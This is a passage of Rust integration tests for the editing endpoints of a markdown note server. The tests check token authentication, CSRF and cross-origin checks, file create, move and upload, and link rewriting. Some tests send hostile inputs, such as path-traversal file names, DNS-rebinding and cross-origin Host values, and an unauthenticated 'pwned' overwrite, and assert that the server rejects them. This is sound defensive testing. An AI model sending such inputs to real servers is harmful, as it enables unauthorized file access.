            "editing {path} must be rejected, got {}",
            resp.status()
        );
    }
}

#[tokio::test]
async fn test_edit_token_required_and_accepted() {
    let repo = TestRepo::new();
    let original = "# Note\n\nbody";
    repo.create_markdown("note.md", original);
    let hash = mbr::edit_auth::hash_token("s3cret-token").unwrap();
    let server = TestServer::start_with_config_fn(&repo, move |config| {
        config.edit_enabled = true;
        config.edit_require_token_on_loopback = true;
        config.edit_token_hash = Some(hash.clone());
    })
    .await;
    server.wait_for_scan().await;

    // Without a token → 401 even on loopback.
    let no_token = server
        .client
        .get(server.url("/.mbr/raw/note.md"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(no_token.status(), 401, "missing token must be 401");

    // With a wrong token → 401.
    let wrong = server
        .client
        .get(server.url("/.mbr/raw/note.md"))
        .header("X-MBR-Edit", "1")
        .header("Authorization", "Bearer nope")
        .send()
        .await
        .unwrap();
    assert_eq!(wrong.status(), 401, "wrong token must be 401");

    // With the right token → 200.
    let ok = server
        .client
        .get(server.url("/.mbr/raw/note.md"))
        .header("X-MBR-Edit", "1")
        .header("Authorization", "Bearer s3cret-token")
        .send()
        .await
        .unwrap();
    assert_eq!(ok.status(), 200, "valid token must be accepted");
}

#[tokio::test]
async fn test_edit_token_enforced_for_loopback_callers_when_configured() {
    let repo = TestRepo::new();
    let original = "# Note\n\nbody";
    let file = repo.create_markdown("note.md", original);
    let hash = mbr::edit_auth::hash_token("s3cret-token").unwrap();
    // `edit_require_token_on_loopback` stays FALSE on purpose: this is the
    // reverse-proxy deployment documented in docs/features/editing.md, where every
    // proxied request reaches mbr from 127.0.0.1. A configured token must still
    // be enforced, or the proxy silently disables authentication entirely.
    let server = TestServer::start_with_config_fn(&repo, move |config| {
        config.edit_enabled = true;
        config.edit_token_hash = Some(hash.clone());
    })
    .await;
    server.wait_for_scan().await;

    let no_token = server
        .client
        .get(server.url("/.mbr/raw/note.md"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(
        no_token.status(),
        401,
        "a configured token must be required even from loopback"
    );

    // Writes are gated too, and the file is untouched.
    let save = server
        .client
        .post(server.url("/.mbr/edit/note.md"))
        .header("X-MBR-Edit", "1")
        .header("Content-Type", "application/json")
        .body(
            serde_json::json!({
                "content": "pwned",
                "base_hash": mbr::edit_auth::content_hash(original.as_bytes()),
            })
            .to_string(),
        )
        .send()
        .await
        .unwrap();
    assert_eq!(save.status(), 401, "unauthenticated save must be 401");
    assert_eq!(std::fs::read_to_string(&file).unwrap(), original);

    // The token holder still gets through.
    let ok = server
        .client
        .get(server.url("/.mbr/raw/note.md"))
        .header("X-MBR-Edit", "1")
        .header("Authorization", "Bearer s3cret-token")
        .send()
        .await
        .unwrap();
    assert_eq!(ok.status(), 200, "valid token must be accepted");
}

#[tokio::test]
async fn test_edit_rejects_dns_rebinding_host_header() {
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note\n\nbody");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // A DNS-rebound page is genuinely same-origin, so only the Host name gives
    // it away. No token is configured, so the Host must name this server.
    for host in ["evil.example.com", "localhost.evil.example.com"] {
        let rebound = server
            .client
            .get(server.url("/.mbr/raw/note.md"))
            .header("X-MBR-Edit", "1")
            .header("Host", host)
            .send()
            .await
            .unwrap();
        assert_eq!(
            rebound.status(),
            403,
            "Host {host} must be rejected, got {}",
            rebound.status()
        );
    }

    // The names the local UI actually uses keep working.
    for host in [
        format!("localhost:{}", server.port),
        format!("127.0.0.1:{}", server.port),
    ] {
        let allowed = server
            .client
            .get(server.url("/.mbr/raw/note.md"))
            .header("X-MBR-Edit", "1")
            .header("Host", &host)
            .send()
            .await
            .unwrap();
        assert_eq!(allowed.status(), 200, "Host {host} must be allowed");
    }
}

#[tokio::test]
async fn test_edit_allows_any_host_when_token_configured() {
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note\n\nbody");
    let hash = mbr::edit_auth::hash_token("s3cret-token").unwrap();
    let server = TestServer::start_with_config_fn(&repo, move |config| {
        config.edit_enabled = true;
        config.edit_token_hash = Some(hash.clone());
    })
    .await;
    server.wait_for_scan().await;

    // Behind a reverse proxy the Host is the public name, so the token — not
    // the Host — is the authority.
    let proxied = server
        .client
        .get(server.url("/.mbr/raw/note.md"))
        .header("X-MBR-Edit", "1")
        .header("Host", "notes.example.com")
        .header("Authorization", "Bearer s3cret-token")
        .send()
        .await
        .unwrap();
    assert_eq!(
        proxied.status(),
        200,
        "a valid token must work behind a proxy with any Host"
    );

    // ...but the token is still the gate.
    let no_token = server
        .client
        .get(server.url("/.mbr/raw/note.md"))
        .header("X-MBR-Edit", "1")
        .header("Host", "notes.example.com")
        .send()
        .await
        .unwrap();
    assert_eq!(no_token.status(), 401);
}

/// The `editEnabled` a page tells its components, as rendered for `host`.
async fn page_edit_enabled(server: &TestServer, path: &str, host: &str) -> bool {
    let html = server
        .client
        .get(server.url(path))
        .header("Host", host)
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    if html.contains("\"editEnabled\": true,") {
        true
    } else {
        assert!(
            html.contains("\"editEnabled\": false,"),
            "no editEnabled in page"
        );
        false
    }
}

#[tokio::test]
async fn test_page_edit_enabled_follows_the_host_gate_without_a_token() {
    // Regression: behind `tailscale serve` (Host = the tailnet name, no token
    // configured) every write is a 403, yet the page said editing was on, so
    // the flashcard deck announced the refusal on every rating.
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note\n\nbody");
    repo.create_markdown("index.md", "# Home\n\nbody");
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
    })
    .await;
    server.wait_for_scan().await;

    let port = server.port;
    for path in ["/note/", "/"] {
        assert!(
            page_edit_enabled(&server, path, &format!("localhost:{port}")).await,
            "{path} at localhost must advertise editing"
        );
        assert!(
            page_edit_enabled(&server, path, &format!("127.0.0.1:{port}")).await,
            "{path} at 127.0.0.1 must advertise editing"
        );
        assert!(
            !page_edit_enabled(&server, path, "avalon.example.ts.net:5201").await,
            "{path} at a Host the endpoints refuse must not advertise editing"
        );
    }
    // The endpoint agrees: the same Host is refused.
    let refused = server
        .client
        .get(server.url("/.mbr/raw/note.md"))
        .header("X-MBR-Edit", "1")
        .header("Host", "avalon.example.ts.net:5201")
        .send()
        .await
        .unwrap();
    assert_eq!(refused.status(), 403);
}

#[tokio::test]
async fn test_edit_enabled_is_not_note_frontmatter() {
    // Regression: the flag rode in the page's frontmatter, so it reached
    // `window.frontmatter` and the info panel listed "Edit enabled: true" as
    // note metadata on every page once editing was on (the GUI default).
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "---\ntitle: Note\n---\n# Note\n\nbody");
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
    })
    .await;
    server.wait_for_scan().await;

    let html = server
        .client
        .get(server.url("/note/"))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(
        html.contains("\"editEnabled\": true,"),
        "page must still enable editing"
    );
    assert!(
        html.contains("<mbr-editor>"),
        "editor button must still render"
    );
    let frontmatter_line = html
        .lines()
        .find(|line| line.contains("\"frontmatter\": "))
        .expect("page carries window.frontmatter");
    assert!(
        frontmatter_line.contains("\"title\":\"Note\""),
        "frontmatter line found: {frontmatter_line}"
    );
    assert!(
        !frontmatter_line.contains("edit_enabled"),
        "edit_enabled leaked into window.frontmatter: {frontmatter_line}"
    );
}

#[tokio::test]
async fn test_page_edit_enabled_on_any_host_when_a_token_is_configured() {
    // With a token the Host is not checked; the 401 → enter-token flow is how a
    // remote reader edits, so the page must keep offering it.
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note\n\nbody");
    let hash = mbr::edit_auth::hash_token("s3cret-token").unwrap();
    let server = TestServer::start_with_config_fn(&repo, move |config| {
        config.edit_enabled = true;
        config.edit_token_hash = Some(hash.clone());
    })
    .await;
    server.wait_for_scan().await;

    assert!(page_edit_enabled(&server, "/note/", "avalon.example.ts.net:5201").await);
}

/// The `reportUpdate` a page tells its components, for a report whose
/// frontmatter claims every variable the button depends on.
async fn page_offers_report_update(
    host: Option<&str>,
    config_fn: impl FnOnce(&mut mbr::server::ServerConfig) + Send + 'static,
) -> bool {
    let repo = TestRepo::new();
    repo.create_markdown(
        "july.md",
        "---\ntype: report\nreport_update: true\ngui_mode: true\nserver_mode: true\n\
         edit_enabled: true\n---\n# July\n\n```ledgeline-report\nid: net\n```\n",
    );
    let server = TestServer::start_with_config_fn(&repo, config_fn).await;
    server.wait_for_scan().await;
    let local = format!("127.0.0.1:{}", server.port);
    let html = server
        .client
        .get(server.url("/july/"))
        .header("Host", host.unwrap_or(&local))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    let on = html.contains("\"reportUpdate\": true,");
    assert_ne!(on, html.contains("\"reportUpdate\": false,"), "one flag");
    on
}

#[tokio::test]
async fn test_report_update_is_offered_only_by_an_editing_app_window() {
    let offered = |gui: bool, edit: bool, found: bool| {
        move |config: &mut mbr::server::ServerConfig| {
            config.gui_mode = gui;
            config.edit_enabled = edit;
            config.report_updates.offer(found);
        }
    };
    assert!(page_offers_report_update(None, offered(true, true, true)).await);
    for (gui, edit, found) in [
        (false, true, true),
        (true, false, true),
        (true, true, false),
        (false, false, false),
    ] {
        assert!(
            !page_offers_report_update(None, offered(gui, edit, found)).await,
            "window: {gui}, editing: {edit}, tool found: {found}"
        );
    }
    // A reader who may not write does not get it either.
    let elsewhere = Some("avalon.example.ts.net:5201");
    assert!(!page_offers_report_update(elsewhere, offered(true, true, true)).await);
}

#[test]
fn test_report_update_is_off_for_every_other_server() {
    // `mbr -s`, and a host app: nothing in a configuration can turn it on.
    let config = mbr::server::ServerConfig::from(&mbr::Config::default());
    assert!(!config.report_updates.offered());
}

#[tokio::test]
async fn test_a_note_lock_outlives_a_configuration_reload() {
    // The app window holds it while another program rewrites the note; a
    // `.mbr/config.toml` saved meanwhile must not hand out a second one.
    use mbr::live::{LiveServer, ReloadOutcome};
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note\n");
    let root = repo.path().to_path_buf();
    let themed = |theme: &str| mbr::Config {
        root_dir: root.clone(),
        theme: theme.to_string(),
        ..Default::default()
    };
    let next = themed("amber");
    let live = LiveServer::init(
        themed("default"),
        false,
        std::sync::Arc::new(move || Ok(next.clone())),
    )
    .unwrap();
    let note = root.canonicalize().unwrap().join("note.md");
    let before = live.current();
    let path = note.clone();
    let held = tokio::task::spawn_blocking(move || before.lock_note_blocking(&path))
        .await
        .unwrap();
    assert!(matches!(live.reload().await, ReloadOutcome::Applied));

    let after = live.current();
    let mut second = tokio::task::spawn_blocking(move || drop(after.lock_note_blocking(&note)));
    let early = tokio::time::timeout(Duration::from_millis(200), &mut second).await;
    assert!(early.is_err(), "locked twice across the reload");
    drop(held);
    second.await.unwrap();
}

#[tokio::test]
async fn test_listings_advertise_editing_and_carry_the_editor() {
    // A listing (home without an index note, or a section folder) hosts
    // `<mbr-editor>` for its "New note" entry point. It used to render without
    // `edit_enabled` at all, so `editEnabled` was false and the element absent.
    let repo = TestRepo::new();
    repo.create_markdown("docs/guide.md", "# Guide\n\nbody");
    repo.create_markdown("top.md", "# Top\n\nbody");
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
    })
    .await;
    server.wait_for_scan().await;

    let port = server.port;
    let local = format!("localhost:{port}");
    for path in ["/", "/docs/"] {
        assert!(
            page_edit_enabled(&server, path, &local).await,
            "listing {path} at localhost must advertise editing"
        );
        let html = server
            .client
            .get(server.url(path))
            .header("Host", &local)
            .send()
            .await
            .unwrap()
            .text()
            .await
            .unwrap();
        assert!(
            html.contains("<mbr-editor new-note></mbr-editor>"),
            "listing {path} must carry the editor element, with its New note button"
        );

        // A Host the write endpoints refuse gets a read-only listing.
        assert!(
            !page_edit_enabled(&server, path, "avalon.example.ts.net:5201").await,
            "listing {path} at a refused Host must not advertise editing"
        );
        let refused = server
            .client
            .get(server.url(path))
            .header("Host", "avalon.example.ts.net:5201")
            .send()
            .await
            .unwrap()
            .text()
            .await
            .unwrap();
        assert!(
            !refused.contains("<mbr-editor"),
            "listing {path} at a refused Host must not carry the editor"
        );
    }
}

#[tokio::test]
async fn test_listing_edit_enabled_false_when_editing_is_off() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/guide.md", "# Guide\n\nbody");
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let port = server.port;
    assert!(!page_edit_enabled(&server, "/docs/", &format!("localhost:{port}")).await);
}

#[tokio::test]
async fn test_page_edit_enabled_false_when_editing_is_off() {
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note\n\nbody");
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let port = server.port;
    assert!(!page_edit_enabled(&server, "/note/", &format!("localhost:{port}")).await);
}

// ==================== File-management editing endpoints ====================

/// POST helper carrying the CSRF header + JSON body for the file endpoints.
async fn edit_post(server: &TestServer, path: &str, body: serde_json::Value) -> reqwest::Response {
    server
        .client
        .post(server.url(path))
        .header("X-MBR-Edit", "1")
        .header("Content-Type", "application/json")
        .body(body.to_string())
        .send()
        .await
        .expect("request failed")
}

#[tokio::test]
async fn test_create_markdown_happy_path() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/create/hello.md",
        serde_json::json!({ "content": "# Hello\n\nbody" }),
    )
    .await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.unwrap();
    assert_eq!(json["url_path"], "/hello/");
    assert_eq!(json["path"], "hello.md");

    let on_disk = std::fs::read_to_string(repo.path().join("hello.md")).unwrap();
    assert_eq!(on_disk, "# Hello\n\nbody");

    // The new page is served immediately.
    assert_eq!(server.get("/hello/").await.status(), 200);
}

#[tokio::test]
async fn test_create_markdown_create_dirs() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // Missing parent without create_dirs → 400, nothing written.
    let resp = edit_post(
        &server,
        "/.mbr/create/new/deep/note.md",
        serde_json::json!({ "content": "# Deep" }),
    )
    .await;
    assert_eq!(resp.status(), 400);
    assert!(!repo.path().join("new/deep/note.md").exists());

    // With create_dirs → 200 and directories created.
    let resp = edit_post(
        &server,
        "/.mbr/create/new/deep/note.md",
        serde_json::json!({ "content": "# Deep", "create_dirs": true }),
    )
    .await;
    assert_eq!(resp.status(), 200);
    assert!(repo.path().join("new/deep/note.md").exists());
}

#[tokio::test]
async fn test_create_markdown_collision_409() {
    let repo = TestRepo::new();
    repo.create_markdown("exists.md", "# Exists");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/create/exists.md",
        serde_json::json!({ "content": "# New" }),
    )
    .await;
    assert_eq!(resp.status(), 409);
    // Original content preserved.
    assert_eq!(
        std::fs::read_to_string(repo.path().join("exists.md")).unwrap(),
        "# Exists"
    );
}

#[tokio::test]
async fn test_create_markdown_non_markdown_extension_400() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/create/notes.txt",
        serde_json::json!({ "content": "not markdown" }),
    )
    .await;
    assert_eq!(resp.status(), 400);
    assert!(!repo.path().join("notes.txt").exists());
}

#[tokio::test]
async fn test_create_markdown_traversal_rejected() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // Percent-encoded slash keeps the ".." segment intact through the client.
    let resp = server
        .client
        .post(server.url("/.mbr/create/..%2Fescape.md"))
        .header("X-MBR-Edit", "1")
        .header("Content-Type", "application/json")
        .body(r#"{"content":"x"}"#)
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 400);
    assert!(!repo.path().parent().unwrap().join("escape.md").exists());
}

/// A move rewrites links in other notes while those notes may be written by
/// someone else. A task toggle on a linking note, racing the move, must keep
/// both its own change and the link rewrite.
#[tokio::test]
async fn test_move_and_toggle_on_a_linking_note_both_land() {
    let repo = TestRepo::new();
    repo.create_markdown("guide.md", "# Guide\n");
    let linking = repo.create_markdown("refs/abs.md", "- [ ] task\n\nSee [g](/guide/).\n");
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
        config.tasks_stamp_done = false;
    })
    .await;
    server.wait_for_scan().await;

    let names = ["guide", "manual"];
    for round in 0..6 {
        let (from, to) = (names[round % 2], names[(round + 1) % 2]);
        let (was, now) = if round % 2 == 0 {
            (' ', 'x')
        } else {
            ('x', ' ')
        };
        let move_url = format!("/.mbr/move/{from}.md");
        let (moved, toggled) = tokio::join!(
            edit_post(
                &server,
                &move_url,
                serde_json::json!({ "to": format!("{to}.md") }),
            ),
            edit_post(
                &server,
                "/.mbr/task",
                serde_json::json!({
                    "path": "refs/abs.md", "line": 1,
                    "expected": format!("- [{was}] task"),
                    "to": if now == 'x' { "done" } else { "open" },
                }),
            ),
        );
        assert_eq!(moved.status(), 200, "round {round}: move");
        assert_eq!(toggled.status(), 200, "round {round}: toggle");
        assert_eq!(
            std::fs::read_to_string(&linking).unwrap(),
            format!("- [{now}] task\n\nSee [g](/{to}/).\n"),
            "round {round}: both writes must survive"
        );
    }
}

/// A toggle racing a move of its own note either lands before the move (and
/// travels with it) or finds the note gone. It must never bring the old file
/// back after the move deleted it.
#[tokio::test]
async fn test_toggle_racing_a_move_of_its_note_is_never_lost_or_resurrected() {
    let repo = TestRepo::new();
    for round in 0..6 {
        repo.create_markdown(&format!("old{round}.md"), "- [ ] task\n");
    }
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
        config.tasks_stamp_done = false;
    })
    .await;
    server.wait_for_scan().await;

    for round in 0..6 {
        let move_url = format!("/.mbr/move/old{round}.md");
        let (moved, toggled) = tokio::join!(
            edit_post(
                &server,
                &move_url,
                serde_json::json!({ "to": format!("new{round}.md") }),
            ),
            edit_post(
                &server,
                "/.mbr/task",
                serde_json::json!({
                    "path": format!("old{round}.md"), "line": 1,
                    "expected": "- [ ] task", "to": "done",
                }),
            ),
        );
        assert_eq!(moved.status(), 200, "round {round}: move");
        assert!(
            !repo.path().join(format!("old{round}.md")).exists(),
            "round {round}: the moved-away note came back"
        );
        let moved_text =
            std::fs::read_to_string(repo.path().join(format!("new{round}.md"))).unwrap();
        if toggled.status() == 200 {
            assert_eq!(moved_text, "- [x] task\n", "round {round}: toggle lost");
        } else {
            assert_eq!(moved_text, "- [ ] task\n", "round {round}");
        }
    }
}

#[cfg(unix)]
#[tokio::test]
async fn test_move_keeps_the_note_permissions() {
    use std::os::unix::fs::PermissionsExt;
    let repo = TestRepo::new();
    let note = repo.create_markdown("private.md", "# Private\n");
    std::fs::set_permissions(&note, std::fs::Permissions::from_mode(0o600)).unwrap();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/move/private.md",
        serde_json::json!({ "to": "secret.md" }),
    )
    .await;
    assert_eq!(resp.status(), 200);
    let mode = std::fs::metadata(repo.path().join("secret.md"))
        .unwrap()
        .permissions()
        .mode();
    assert_eq!(mode & 0o777, 0o600, "mode after move: {mode:o}");
}

#[tokio::test]
async fn test_move_markdown_rewrites_inbound_links() {
    let repo = TestRepo::new();
    repo.create_markdown("guide.md", "# Guide\n\nThe guide.");
    // Three inbound link forms from a sibling folder: absolute, relative,
    // and a reference definition (its [g][ref] use must stay untouched).
    repo.create_markdown("refs/abs.md", "See [g](/guide/).");
    repo.create_markdown("refs/rel.md", "See [g](../guide/).");
    repo.create_markdown("refs/refdef.md", "See [g][ref].\n\n[ref]: /guide/\n");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/move/guide.md",
        serde_json::json!({ "to": "manual.md" }),
    )
    .await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.unwrap();
    assert_eq!(json["from_url"], "/guide/");
    assert_eq!(json["url_path"], "/manual/");

    // All three inbound forms rewritten on disk.
    assert_eq!(
        std::fs::read_to_string(repo.path().join("refs/abs.md")).unwrap(),
        "See [g](/manual/)."
    );
    assert_eq!(
        std::fs::read_to_string(repo.path().join("refs/rel.md")).unwrap(),
        "See [g](../manual/)."
    );
    let refdef = std::fs::read_to_string(repo.path().join("refs/refdef.md")).unwrap();
    assert!(
        refdef.contains("[ref]: /manual/"),
        "ref def rewritten: {refdef}"
    );
    assert!(refdef.contains("[g][ref]"), "ref use untouched: {refdef}");

    // MoveResponse.rewritten lists the three source pages.
    let urls: Vec<&str> = json["rewritten"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap())
        .collect();
    assert!(urls.contains(&"/refs/abs/"), "rewritten={urls:?}");
    assert!(urls.contains(&"/refs/rel/"), "rewritten={urls:?}");
    assert!(urls.contains(&"/refs/refdef/"), "rewritten={urls:?}");

    // Old file gone, new file present; old URL 404s, new URL serves.
    assert!(!repo.path().join("guide.md").exists());
    assert!(repo.path().join("manual.md").exists());
    assert_eq!(server.get("/guide/").await.status(), 404);
    assert_eq!(server.get("/manual/").await.status(), 200);
}

#[tokio::test]
async fn test_move_markdown_rename_rewrites_bare_wikilinks_with_guard() {
    let repo = TestRepo::new();
    // The note to rename (title differs from stem so [[alpha]] resolves by stem).
    repo.create_markdown("x/alpha.md", "# Alpha X\n\nbody");
    // A referrer whose [[alpha]] resolves globally to /x/alpha/.
    repo.create_markdown("notes/ref.md", "See [[alpha]].");
    // A decoy note also named "alpha" in a later-sorting folder, plus a sibling
    // whose [[alpha]] resolves to the DECOY (same-folder-first), not /x/alpha/.
    repo.create_markdown("zdecoy/alpha.md", "# Zdecoy Alpha\n\nbody");
    repo.create_markdown("zdecoy/other.md", "See [[alpha]].");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/move/x/alpha.md",
        serde_json::json!({ "to": "x/omega.md" }),
    )
    .await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.unwrap();

    // Referrer resolving to the renamed note is rewritten...
    assert_eq!(
        std::fs::read_to_string(repo.path().join("notes/ref.md")).unwrap(),
        "See [[omega]]."
    );
    // ...but the decoy's sibling [[alpha]] (a DIFFERENT note) is left intact.
    assert_eq!(
        std::fs::read_to_string(repo.path().join("zdecoy/other.md")).unwrap(),
        "See [[alpha]]."
    );

    let wikis: Vec<&str> = json["wikilinks_rewritten"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap())
        .collect();
    assert!(wikis.contains(&"/notes/ref/"), "wikilinks={wikis:?}");
    assert!(!wikis.contains(&"/zdecoy/other/"), "wikilinks={wikis:?}");

    assert!(!repo.path().join("x/alpha.md").exists());
    assert!(repo.path().join("x/omega.md").exists());
}

#[tokio::test]
async fn test_move_markdown_collision_409() {
    let repo = TestRepo::new();
    repo.create_markdown("guide.md", "# Guide");
    repo.create_markdown("other.md", "# Other");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/move/guide.md",
        serde_json::json!({ "to": "other.md" }),
    )
    .await;
    assert_eq!(resp.status(), 409);
    // Both files intact.
    assert!(repo.path().join("guide.md").exists());
    assert_eq!(
        std::fs::read_to_string(repo.path().join("other.md")).unwrap(),
        "# Other"
    );
}

#[tokio::test]
async fn test_move_markdown_traversal_rejected() {
    let repo = TestRepo::new();
    repo.create_markdown("guide.md", "# Guide");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = edit_post(
        &server,
        "/.mbr/move/guide.md",
        serde_json::json!({ "to": "../escape.md" }),
    )
    .await;
    assert_eq!(resp.status(), 400);
    assert!(
        repo.path().join("guide.md").exists(),
        "source must be intact"
    );
    assert!(!repo.path().parent().unwrap().join("escape.md").exists());
}

#[tokio::test]
async fn test_mkdir_happy_and_idempotent() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = server
        .client
        .post(server.url("/.mbr/mkdir/newdir"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.unwrap();
    assert_eq!(json["path"], "newdir");
    assert!(repo.path().join("newdir").is_dir());

    // Idempotent: pre-creating an existing folder succeeds again.
    let resp2 = server
        .client
        .post(server.url("/.mbr/mkdir/newdir"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(resp2.status(), 200);
}

#[tokio::test]
async fn test_mkdir_file_in_the_way_409() {
    let repo = TestRepo::new();
    repo.create_markdown("occupied.md", "# Occupied");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let resp = server
        .client
        .post(server.url("/.mbr/mkdir/occupied.md"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 409);
}

#[tokio::test]
async fn test_file_ops_disabled_returns_403() {
    let repo = TestRepo::new();
    repo.create_markdown("guide.md", "# Guide");
    let server = TestServer::start(&repo).await; // editing OFF
    server.wait_for_scan().await;

    let create = edit_post(
        &server,
        "/.mbr/create/x.md",
        serde_json::json!({ "content": "x" }),
    )
    .await;
    assert_eq!(create.status(), 403);
    let mv = edit_post(
        &server,
        "/.mbr/move/guide.md",
        serde_json::json!({ "to": "y.md" }),
    )
    .await;
    assert_eq!(mv.status(), 403);
    let mk = server
        .client
        .post(server.url("/.mbr/mkdir/d"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(mk.status(), 403);
}

#[tokio::test]
async fn test_file_ops_missing_csrf_and_cross_origin_403() {
    let repo = TestRepo::new();
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // Missing X-MBR-Edit header → 403.
    let no_csrf = server
        .client
        .post(server.url("/.mbr/create/x.md"))
        .header("Content-Type", "application/json")
        .body(r#"{"content":"x"}"#)
        .send()
        .await
        .unwrap();
    assert_eq!(no_csrf.status(), 403);

    // Cross-origin request → 403.
    let cross = server
        .client
        .post(server.url("/.mbr/mkdir/d"))
        .header("X-MBR-Edit", "1")
        .header("Origin", "http://evil.example.com")
        .send()
        .await
        .unwrap();
    assert_eq!(cross.status(), 403);
}

#[tokio::test]
async fn test_file_ops_token_required_401() {
    let repo = TestRepo::new();
    let hash = mbr::edit_auth::hash_token("s3cret-token").unwrap();
    let server = TestServer::start_with_config_fn(&repo, move |config| {
        config.edit_enabled = true;
        config.edit_require_token_on_loopback = true;
        config.edit_token_hash = Some(hash.clone());
    })
    .await;
    server.wait_for_scan().await;

    // No token → 401 even on loopback.
    let no_token = edit_post(
        &server,
        "/.mbr/create/x.md",
        serde_json::json!({ "content": "x" }),
    )
    .await;
    assert_eq!(no_token.status(), 401);

    // Wrong token → 401.
    let wrong = server
        .client
        .post(server.url("/.mbr/create/x.md"))
        .header("X-MBR-Edit", "1")
        .header("Authorization", "Bearer nope")
        .header("Content-Type", "application/json")
        .body(r#"{"content":"x"}"#)
        .send()
        .await
        .unwrap();
    assert_eq!(wrong.status(), 401);

    // Correct token → 200.
    let ok = server
        .client
        .post(server.url("/.mbr/create/note.md"))
        .header("X-MBR-Edit", "1")
        .header("Authorization", "Bearer s3cret-token")
        .header("Content-Type", "application/json")
        .body(serde_json::json!({ "content": "# Note" }).to_string())
        .send()
        .await
        .unwrap();
    assert_eq!(ok.status(), 200);
}

// ==================== Asset upload endpoint ====================

/// Minimal percent-encoder for a query-parameter value (RFC 3986 unreserved
/// pass through; everything else is `%XX` over UTF-8 bytes).
fn q(value: &str) -> String {
    value
        .bytes()
        .map(|b| match b {
            b'a'..=b'z' | b'A'..=b'Z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                (b as char).to_string()
            }
            _ => format!("%{b:02X}"),
        })
        .collect()
}

/// Builds the `/.mbr/upload?dir=&name=` URL for the given params.
fn upload_url(dir: &str, name: &str) -> String {
    format!("/.mbr/upload?dir={}&name={}", q(dir), q(name))
}

/// POST helper for `/.mbr/upload` carrying the CSRF header + raw file bytes.
async fn upload_post(
    server: &TestServer,
    dir: &str,
    name: &str,
    bytes: Vec<u8>,
) -> reqwest::Response {
    server
        .client
        .post(server.url(&upload_url(dir, name)))
        .header("X-MBR-Edit", "1")
        .header("Content-Type", "application/octet-stream")
        .body(bytes)
        .send()
        .await
        .expect("request failed")
}

#[tokio::test]
async fn test_upload_happy_path() {
    let repo = TestRepo::new();
    // Upload lands next to an existing note in its own folder (the norm).
    repo.create_markdown("notes/note.md", "# Note");
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let bytes = b"\x89PNG\r\n\x1a\nfake-png-bytes".to_vec();
    let resp = upload_post(&server, "notes", "pic.png", bytes.clone()).await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.unwrap();
    assert_eq!(json["url"], "/notes/pic.png");
    assert_eq!(json["path"], "notes/pic.png");
    assert_eq!(json["name"], "pic.png");

    // Exact bytes are on disk at the reported path.
    let on_disk = std::fs::read(repo.path().join("notes/pic.png")).unwrap();
    assert_eq!(on_disk, bytes);
}

#[tokio::test]
async fn test_upload_collision_suffixes_name() {
